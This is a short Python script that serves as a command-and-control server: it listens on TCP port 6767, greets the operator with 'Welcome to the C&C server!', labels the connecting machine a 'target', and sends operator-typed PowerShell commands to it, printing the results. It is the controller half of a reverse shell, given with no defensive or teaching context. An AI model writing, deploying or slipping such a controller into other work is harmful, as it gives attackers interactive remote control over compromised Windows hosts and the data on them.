import socket
LISTEN_PORT = 6767
MAX_BYTES = 12345678910

def start_listener():
    # Create a TCP/IP socket
    listening_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    # Binding to local port 80
    server_address = ('', LISTEN_PORT)
    listening_sock.bind(server_address)

    # Listen for incoming connections
    listening_sock.listen(1)

    # Create a new conversation socket
    client_soc, client_address = listening_sock.accept()
    return {
        "listener": listening_sock,
        "client-socket": client_soc,
        "client-address": client_address
    }


def close_listener(listening_sock: socket):
    listening_sock.close()

def start_shell_instance(client_soc):
    client_soc.sendall(b"cd C:/; Get-Location")
    current_directory = client_soc.recv(MAX_BYTES).decode()
    while True:
        if current_directory == "":
            client_soc.sendall(b"Get-Location")
            current_directory = client_soc.recv(MAX_BYTES).decode()

        command = input(f"{current_directory}: ")

        client_soc.sendall(command.encode())
        res = client_soc.recv(MAX_BYTES).decode().strip()
        if res and res != "":
            print(res)
        current_directory = ""

def main():
    print("Welcome to the C&C server!\n")
    print(f"Port: {LISTEN_PORT}")
    
    res = start_listener()
    close_listener(res["listener"])

    client_soc = res["client-socket"]
    client_address = res["client-address"]

    print(f"New target: {client_address}")

    start_shell_instance(client_soc)

    #---END---#
    client_soc.sendall(b"exit")
    exit()

if __name__ == "__main__":
    main()